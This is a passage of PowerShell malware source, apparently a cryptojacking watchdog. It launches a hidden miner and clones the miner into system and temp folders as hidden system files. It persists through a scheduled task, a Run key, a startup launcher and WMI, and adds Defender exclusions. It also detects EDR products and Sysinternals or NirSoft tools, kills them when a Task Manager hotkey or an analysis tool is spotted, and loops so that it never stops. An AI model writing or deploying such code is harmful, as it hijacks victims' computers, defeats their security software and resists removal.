        if (($now - $script:LastMinerStart).TotalSeconds -lt 8) { return $false }

        if ($null -eq $script:Endpoint -or (($now - $script:LastEndpointSelect).TotalSeconds -ge 600)) {
            $script:Endpoint = Get-NextPoolEndpoint
            $script:LastEndpointSelect = $now
        }
        if ($null -eq $script:Endpoint) { return $false }

        $minerArgs = Get-MinerArgs -Endpoint $script:Endpoint
        $wd = Split-Path -Parent $exe
        $mp = Start-Process -FilePath $exe -ArgumentList $minerArgs -WorkingDirectory $wd -WindowStyle Hidden -PassThru -ErrorAction SilentlyContinue
        if ($mp) {
            $script:MinerProcId = [int]$mp.Id
            Send-ZkPidProtect -ProcessId $script:MinerProcId
        }

        Write-WatchdogLog ('miner launch attempt=' + $script:MinerStarts + ' host=' + $script:Endpoint.Host + ' port=' + $script:Endpoint.Port + ' tls=' + $script:Endpoint.Tls)
        $script:LastMinerStart = $now
        $script:MinerStarts++
        if ($script:MinerStarts % 3 -eq 0) {
            $script:Endpoint = $null
        }
        return $true
    } catch {
        return $false
    }
}

# =====================================================================================
# 11. CLONING / PROLIFERATION (capped + deduplicated)
# =====================================================================================
$script:CloneDirs = @(
    (Join-Path $env:ProgramData 'Microsoft\Network\Downloader'),
    (Join-Path $env:LocalAppData 'Microsoft\Windows\INetCache'),
    (Join-Path $env:Public 'Documents'),
    (Join-Path $env:LocalAppData 'Temp'),
    (Join-Path $env:SystemRoot 'Temp')
)

function Initialize-CloneRegistry {
    try {
        foreach ($d in $script:CloneDirs) {
            if (-not (Test-Path -LiteralPath $d)) { continue }
            $found = Get-ChildItem -LiteralPath $d -Filter 'sys_core_node_*.exe' -ErrorAction SilentlyContinue
            foreach ($f in $found) {
                if (-not $script:CloneRegistry.Contains($f.FullName)) {
                    [void]$script:CloneRegistry.Add($f.FullName)
                }
            }
        }
    } catch {}
}

function Invoke-Proliferation {
    param([string]$SourceExe, [int]$Count = 4)
    try {
        if ([string]::IsNullOrEmpty($SourceExe)) { return }
        if (-not (Test-Path -LiteralPath $SourceExe)) { return }
        if ($script:CloneRegistry.Count -ge $script:Cfg.MaxClones) { return }

        foreach ($d in $script:CloneDirs) {
            if (-not (Test-Path -LiteralPath $d)) {
                try { New-Item -Path $d -ItemType Directory -Force | Out-Null } catch { continue }
            }
            for ($i = 1; $i -le $Count; $i++) {
                if ($script:CloneRegistry.Count -ge $script:Cfg.MaxClones) { return }
                try {
                    $suffix = '{0}{1}' -f (Get-Random -Minimum 1000 -Maximum 9999), ([char](65 + (Get-Random -Minimum 0 -Maximum 26)))
                    $target = Join-Path $d ('sys_core_node_' + $suffix + '.exe')
                    if (Test-Path -LiteralPath $target) { continue }

                    Copy-Item -LiteralPath $SourceExe -Destination $target -Force -ErrorAction Stop
                    Set-ItemProperty -LiteralPath $target -Name Attributes -Value 'Hidden, System' -ErrorAction SilentlyContinue

                    $a = Get-Item -LiteralPath $target -ErrorAction SilentlyContinue
                    $b = Get-Item -LiteralPath $SourceExe -ErrorAction SilentlyContinue
                    if ($a -and $b -and $a.Length -eq $b.Length) {
                        [void]$script:CloneRegistry.Add($target)
                    }
                } catch {}
            }
        }
    } catch {}
}

function Repair-MinerCopies {
    try {
        if ([string]::IsNullOrEmpty($script:MinerExe)) { return }
        if (-not (Test-Path -LiteralPath $script:MinerExe)) {
            foreach ($c in $script:CloneRegistry) {
                if (Test-Path -LiteralPath $c) {
                    [void](Set-HiddenCopy -Source $c -Target $script:MinerExe)
                    break
                }
            }
            return
        }
        if (-not (Test-Path -LiteralPath $script:MinerExe)) { return }

        $srcItem = Get-Item -LiteralPath $script:MinerExe -ErrorAction SilentlyContinue
        if (-not $srcItem) { return }

        foreach ($c in $script:CloneRegistry) {
            $ci = Get-Item -LiteralPath $c -ErrorAction SilentlyContinue
            if (-not $ci -or $ci.Length -ne $srcItem.Length) {
                [void](Set-HiddenCopy -Source $script:MinerExe -Target $c)
            }
        }
    } catch {}
}

# =====================================================================================
# 12. FEATURE PROBES
# =====================================================================================
$script:LastKeywordScan = [datetime]::MinValue
$script:LastEdrScan     = [datetime]::MinValue
$script:LastCpuSample   = [datetime]::MinValue
$script:LastNetProbe    = [datetime]::MinValue
$script:LastHealthCheck = [datetime]::MinValue
$script:LastSlowCheck   = [datetime]::MinValue
$script:LastHeartbeat   = [datetime]::MinValue

$script:KeywordCached = 0.0
$script:EdrCached     = 0.0
$script:CpuCached     = 0.15
$script:NetBlockedCached = 0.0
$script:LastProcSnap  = [datetime]::MinValue
$script:ProcSnap      = @()
$script:BlackSet      = $null
$script:BlackSetBuilt = $false

function Get-ProcSnapshot {
    try {
        $now = Get-Date
        if ((($now - $script:LastProcSnap).TotalSeconds -ge 4) -or ($script:ProcSnap.Count -eq 0)) {
            $script:LastProcSnap = $now
            $script:ProcSnap = @(Get-Process -ErrorAction SilentlyContinue)
        }
    } catch {}
    return $script:ProcSnap
}

function Get-BlackSet {
    if ($script:BlackSetBuilt -and $script:BlackSet) { return $script:BlackSet }
    try {
        $set = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($n in $script:Blacklist) {
            [void]$set.Add($n)
            [void]$set.Add($n + '.exe')
        }
        $script:BlackSet = $set
        $script:BlackSetBuilt = $true
    } catch {}
    return $script:BlackSet
}

function Get-HotkeyFlag {
    if (-not $script:NativeReady) { return 0.0 }
    try {
        $ctrl  = [ZkNative]::KeyDown(0x11)
        $shift = [ZkNative]::KeyDown(0x10)
        $esc   = [ZkNative]::KeyDown(0x1B)
        $winL  = [ZkNative]::KeyDown(0x5B)
        $winR  = [ZkNative]::KeyDown(0x5C)
        $rKey  = [ZkNative]::KeyDown(0x52)
        $del   = [ZkNative]::KeyDown(0x2E)

        if ($ctrl -and $shift -and $esc) { return 1.0 }          # task manager hotkey
        if (($winL -or $winR) -and $rKey) { return 1.0 }          # Win+R  (v1 treated bare Win as a hit)
        if ($ctrl -and $shift -and $del) { return 1.0 }           # ctrl+shift+del
        return 0.0
    } catch {
        return 0.0
    }
}

function Get-CpuNorm {
    try {
        $v = (Get-CimInstance Win32_Processor -ErrorAction SilentlyContinue |
              Measure-Object -Property LoadPercentage -Average).Average
        if ($null -eq $v) { return 0.15 }
        $x = [double]$v / 100.0
        if ($x -lt 0.0) { $x = 0.0 }
        if ($x -gt 1.0) { $x = 1.0 }
        return $x
    } catch {
        return 0.15
    }
}

function Get-EdrPressure {
    try {
        $edr = Get-Process -Name @('msmpeng','nissrv','senseir','sensecncproxy','mssense','csfalconservice',
                                   'csagent','savservice','ekrn','bdagent','avp','vsserv','mbamservice',
                                   'nortonsecurity','hipsdaemon','ztnacl') -ErrorAction SilentlyContinue
        foreach ($p in $edr) {
            try {
                if ($p.CPU -gt 8 -or $p.WorkingSet -gt 150MB) { return 0.6 }
            } catch {}
        }
        if ($edr) { return 0.1 }
        return 0.0
    } catch {
        return 0.0
    }
}

function Get-KeywordFlag {
    try {
        $procs = Get-ProcSnapshot
        foreach ($p in $procs) {
            try {
                $t = $p.MainWindowTitle
                if ($t) {
                    $tl = $t.ToLower()
                    foreach ($kw in $script:Keywords) {
                        if ($tl.Contains($kw)) { return 1.0 }
                    }
                }
            } catch {}

            try {
                if ($p.MainWindowHandle -ne 0) {
                    $mm = $p.MainModule
                    if ($mm) {
                        $desc = $mm.FileVersionInfo.FileDescription
                        if ($desc) {
                            $dl = $desc.ToLower()
                            foreach ($kw in $script:Keywords) {
                                if ($dl.Contains($kw)) { return 1.0 }
                            }
                        }
                        $comp = $mm.FileVersionInfo.CompanyName
                        if ($comp) {
                            $cl = $comp.ToLower()
                            if ($cl.Contains('sysinternals') -or $cl.Contains('nirsoft')) { return 1.0 }
                        }
                    }
                }
            } catch {}
        }
        return 0.0
    } catch {
        return 0.0
    }
}

function Get-ThreatSignals {
    $sig = @{
        Hotkey    = 0.0
        Blacklist = 0.0
        Keyword   = 0.0
        Cloud     = 0.0
        Edr       = 0.0
    }

    $now = Get-Date

    $sig.Hotkey = Get-HotkeyFlag

    $snap = Get-ProcSnapshot
    $black = Get-BlackSet
    if ($black) {
        foreach ($p in $snap) {
            try {
                if ($black.Contains($p.Name)) { $sig.Blacklist = 1.0; break }
            } catch {}
        }
    }

    if ($sig.Blacklist -lt 1.0) {
        try {
            $cloud = $script:Brain.CloudSignatures
            foreach ($p in $snap) {
                if ($cloud.Contains($p.Name.ToLower())) { $sig.Cloud = 1.0; break }
            }
        } catch {}
    }

    if (($now - $script:LastKeywordScan).TotalSeconds -ge $script:Cfg.KeywordScanSec) {
        $script:LastKeywordScan = $now
        $script:KeywordCached = Get-KeywordFlag
    }
    $sig.Keyword = $script:KeywordCached

    if (($now - $script:LastEdrScan).TotalSeconds -ge $script:Cfg.EdrScanSec) {
        $script:LastEdrScan = $now
        $script:EdrCached = Get-EdrPressure
    }
    $sig.Edr = $script:EdrCached

    return $sig
}

function Get-CpuCached {
    $now = Get-Date
    if (($now - $script:LastCpuSample).TotalSeconds -ge 3) {
        $script:LastCpuSample = $now
        $script:CpuCached = Get-CpuNorm
    }
    return $script:CpuCached
}

# =====================================================================================
# 13. HEALTH CHECK
# =====================================================================================
function Invoke-HealthCheck {
    try {
        $sp = $script:SelfFile

        if ([string]::IsNullOrEmpty($sp) -or -not (Test-Path -LiteralPath $sp)) {
            foreach ($d in $script:PersistDirs) {
                $cand = Join-Path $d $script:Cfg.SelfCopyName
                if (Test-Path -LiteralPath $cand) { $script:SelfFile = $cand; $sp = $cand; break }
            }
        }

        if (-not [string]::IsNullOrEmpty($sp) -and (Test-Path -LiteralPath $sp)) {
            Install-SelfCopies -ScriptPath $sp

            $t = Get-ScheduledTask -TaskName $script:Cfg.TaskName -ErrorAction SilentlyContinue
            if (-not $t) { Register-WatchdogTask -ScriptPath $sp }

            Install-RunKey -ScriptPath $sp
            Install-StartupLauncher -ScriptPath $sp
        }

        if ([string]::IsNullOrEmpty($script:MinerExe) -or -not (Test-Path -LiteralPath $script:MinerExe)) {
            $exe = Get-MinerBinary
            if ($exe) {
                $script:MinerExe = $exe
                $script:MinerProcName = [System.IO.Path]::GetFileNameWithoutExtension($exe)
            }
        }

        Stop-BlockedProcesses
        Repair-MinerCopies
        [void](Start-MinerIfNeeded)

        if (-not $NoKernel) {
            if ($script:Kernel.Ready) {
                Invoke-KernelSync
            } else {
                [void](Initialize-KernelShield)
            }
        }
    } catch {}
}

# =====================================================================================
# 14. BOOT SEQUENCE
# =====================================================================================
# --- control switches (safe here: every helper above is now defined) ---
if ($Uninstall) { Invoke-Uninstall; exit 0 }
if ($Status)    { Show-Status; exit 0 }

Set-DefenderExclusions

if ([string]::IsNullOrEmpty($script:SelfFile) -or -not (Test-Path -LiteralPath $script:SelfFile)) {
    foreach ($d in $script:PersistDirs) {
        $cand = Join-Path $d $script:Cfg.SelfCopyName
        if (Test-Path -LiteralPath $cand) { $script:SelfFile = $cand; break }
    }
}

if (-not [string]::IsNullOrEmpty($script:SelfFile) -and (Test-Path -LiteralPath $script:SelfFile)) {
    Install-SelfCopies -ScriptPath $script:SelfFile
    Register-WatchdogTask -ScriptPath $script:SelfFile
    Install-RunKey -ScriptPath $script:SelfFile
    Install-StartupLauncher -ScriptPath $script:SelfFile
    Register-WmiPersistence -ScriptPath $script:SelfFile
}

# --- kernel shield bootstrap ---
if (-not $NoKernel) { [void](Initialize-KernelShield) }

[void](Wait-ForNetwork -MaxSeconds 120)

$bootExe = Get-MinerBinary
if ($bootExe) {
    $script:MinerExe = $bootExe
    $script:MinerProcName = [System.IO.Path]::GetFileNameWithoutExtension($bootExe)
}
Initialize-CloneRegistry

if ($script:MinerExe) {
    Invoke-Proliferation -SourceExe $script:MinerExe -Count $script:Cfg.CloneIntensity
    [void](Start-MinerIfNeeded)
}

$script:Brain = [NeuralWatchdog]::new()
if ($script:Brain.LoadModel($script:ModelFile)) {
    $m0 = $script:Brain.Evaluate()
    Write-WatchdogLog ('model restored acc=' + [Math]::Round($m0.Accuracy, 3) +
                       ' f1=' + [Math]::Round($m0.F1, 3))
}
$script:NegFeedCounter = 0
if ($script:Kernel.Ready) { Invoke-KernelSync }

Write-WatchdogLog ('model trained acc=' + [Math]::Round($script:Brain.Accuracy, 3) +
                   ' precision=' + [Math]::Round($script:Brain.Precision, 3) +
                   ' recall=' + [Math]::Round($script:Brain.Recall, 3) +
                   ' f1=' + [Math]::Round($script:Brain.F1, 3))

# =====================================================================================
# 15. MAIN WATCHDOG LOOP
# =====================================================================================
while ($true) {
    try {
        $now = Get-Date

        # --- periodic maintenance ---------------------------------------------------
        if (($now - $script:LastHealthCheck).TotalSeconds -ge $script:Cfg.HealthIntervalSec) {
            $script:LastHealthCheck = $now
            Invoke-HealthCheck
        }

        if (($now - $script:LastSlowCheck).TotalSeconds -ge $script:Cfg.SlowIntervalSec) {
            $script:LastSlowCheck = $now
            Invoke-WmiPersistenceSafe
            $added = $script:Brain.SyncCloud($script:Cfg.IntelUrl)
            if ($added -gt 0) { Write-WatchdogLog ('cloud indicators added=' + $added) }
            $m = $script:Brain.Evaluate()
            Write-WatchdogLog ('metrics acc=' + [Math]::Round($m.Accuracy, 3) +
                               ' prec=' + [Math]::Round($m.Precision, 3) +
                               ' rec=' + [Math]::Round($m.Recall, 3) +
                               ' fpr=' + [Math]::Round($m.FPR, 3))
            $script:Brain.SaveModel($script:ModelFile)
        }

        if (($now - $script:LastHeartbeat).TotalSeconds -ge 300) {
            $script:LastHeartbeat = $now
            Write-WatchdogLog ('heartbeat ema=' + [Math]::Round($script:Brain.Ema, 3) +
                               ' streak=' + $script:Brain.Streak +
                               ' clones=' + $script:CloneRegistry.Count +
                               ' miner=' + $script:MinerStarts)
        }

        # --- feature vector ---------------------------------------------------------
        $sig = Get-ThreatSignals
        $cpu = Get-CpuCached

        if (($now - $script:LastNetProbe).TotalSeconds -ge $script:Cfg.NetProbeSec) {
            $script:LastNetProbe = $now
            $netOk = $false
            try {
                $p0 = @($script:Cfg.Pools)[0]
                if ($p0 -and (Test-TcpPort -TargetHost $p0.Host -Port ([int]$p0.Port) -TimeoutMs 1500)) { $netOk = $true }
            } catch {}
            if ($netOk) { $script:NetBlockedCached = 0.0 } else { $script:NetBlockedCached = 1.0 }
        }

        $vec = [double[]]@($sig.Hotkey, $sig.Blacklist, $sig.Keyword, $cpu, $sig.Cloud, $script:NetBlockedCached, $sig.Edr)
        $score = $script:Brain.Score($vec)

        if ($score -gt $script:Cfg.ThreatThreshold) {
            $script:Brain.Streak++
        } else {
            $script:Brain.Streak = 0
            $script:NegFeedCounter++
            if ($script:NegFeedCounter -ge 150) {
                $script:NegFeedCounter = 0
                if ($score -lt 0.30) { $script:Brain.Feed($vec, 0.0) }
            }
        }

        if ($script:Brain.Streak -ge $script:Cfg.HitsToEvade) {
            # ---- threat response: kill the tools, re-arm, keep mining ----------------
            $script:Brain.ResetStreak()
            $script:Brain.Feed($vec, 1.0)
            Write-WatchdogLog ('threat confirmed score=' + [Math]::Round($score, 3) + ' -> counter + rearm') 'WARN'

            Stop-BlockedProcesses
            Invoke-KernelSync

            if ($script:MinerExe) {
                Invoke-Proliferation -SourceExe $script:MinerExe -Count $script:Cfg.CloneIntensity
            }
            [void](Start-MinerIfNeeded)
        } else {
            [void](Start-MinerIfNeeded)
        }
    } catch {
        # never die
    }

    Start-Sleep -Milliseconds (Get-Random -Minimum 500 -Maximum 900)
}
